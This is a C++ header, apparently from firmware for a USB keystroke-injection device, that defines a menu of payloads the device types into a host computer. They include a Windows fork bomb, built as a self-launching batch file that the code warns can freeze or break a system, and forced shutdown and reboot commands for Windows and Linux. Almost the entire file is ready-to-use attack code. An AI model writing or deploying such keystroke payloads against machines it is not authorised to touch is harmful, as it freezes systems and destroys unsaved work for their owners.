#pragma once

#include "engine/HidController.h"
#include "engine/KeyMap.h"

// --- Keyboard Shortcuts ---
#define LINUX_TERMINAL_SHORTCUT "Super+T" // Also can be "Control+Alt+T" on many Linux distros
#define WIN_RUN_SHORTCUT "Super+R"

// --- Payloads (only for quicker usage, you can remove this section or ignore it) ---
#define PAYLOAD_LINUX_TERMINAL_TEST 0
#define PAYLOAD_WINDOWS_FORK_BOMB 1 // Be careful with this payload, it can freeze or even break your system
#define PAYLOAD_LINUX_SHUTDOWN 2
#define PAYLOAD_LINUX_REBOOT 3
#define PAYLOAD_WINDOWS_SHUTDOWN 4
#define PAYLOAD_WINDOWS_REBOOT 5

// --- Function pointer type ---
using PayloadFn = void (*)(HidController&);

// --- Quick Run ---
inline void qr_linux_terminal(HidController& hid) {
    (void) hid.eval(LINUX_TERMINAL_SHORTCUT);
    vTaskDelay(100);
}

inline void qr_windows_cmd(HidController& hid) {
    (void) hid.eval(WIN_RUN_SHORTCUT);
    vTaskDelay(200);
    (void) hid.type("CMD");
    vTaskDelay(10);
    (void) hid.eval("Enter");
    vTaskDelay(200);
}

// --- Payload implementations ---
inline void payload_linux_terminal_test(HidController& hid) {
#if !DISABLE_USB_HID
    qr_linux_terminal(hid);
    (void) hid.type("echo \"Hello World\"");
    vTaskDelay(10);
    (void) hid.eval("Enter");
#endif
}

inline void payload_linux_shutdown(HidController& hid) {
#if !DISABLE_USB_HID
    qr_linux_terminal(hid);
    (void) hid.type("shutdown now");
    vTaskDelay(10);
    (void) hid.eval("Enter");
#endif
}

inline void payload_linux_reboot(HidController& hid) {
#if !DISABLE_USB_HID
    qr_linux_terminal(hid);
    (void) hid.type("reboot");
    vTaskDelay(10);
    (void) hid.eval("Enter");
#endif
}

inline void payload_windows_fork_bomb(HidController& hid) {
#if !DISABLE_USB_HID
    qr_windows_cmd(hid);
    (void) hid.type("echo @echo off > script.bat");
    vTaskDelay(10);
    (void) hid.eval("Enter");
    vTaskDelay(50);
    (void) hid.type("echo start script.bat >> script.bat");
    vTaskDelay(10);
    (void) hid.eval("Enter");
    vTaskDelay(50);
    (void) hid.type("echo pause >> script.bat");
    vTaskDelay(10);
    (void) hid.eval("Enter");
    vTaskDelay(10);
    vTaskDelay(50);
    (void) hid.type("script.bat");
    vTaskDelay(10);
    (void) hid.eval("Enter");
#endif
}

inline void payload_windows_shutdown(HidController& hid) {
#if !DISABLE_USB_HID
    qr_windows_cmd(hid);
    (void) hid.type("shutdown /s /f /t 0");
    vTaskDelay(10);
    (void) hid.eval("Enter");
#endif
}

inline void payload_windows_reboot(HidController& hid) {
#if !DISABLE_USB_HID
    qr_windows_cmd(hid);
    (void) hid.type("shutdown /r /f /t 0");
    vTaskDelay(10);
    (void) hid.eval("Enter");
#endif
}

// --- Pointer array ---
inline PayloadFn payloads[] = {
    payload_linux_terminal_test,
    payload_windows_fork_bomb,
    payload_linux_shutdown,
    payload_linux_reboot,
    payload_windows_shutdown,
    payload_windows_reboot
};

inline std::string payloadsName[] = {
    "Linux Terminal Test",
    "Windows Fork Bomb *",
    "Linux Shutdown",
    "Linux Reboot",
    "Windows Shutdown",
    "Windows Reboot",
};

inline const size_t payloadCount = std::size(payloads);

inline const char payloadsTitle = std::size(payloadsName);

// --- Dispatcher ---
inline bool executePayload(size_t index, HidController& hid) {
    if (index >= payloadCount) return false;
    payloads[index](hid);
    return true;
}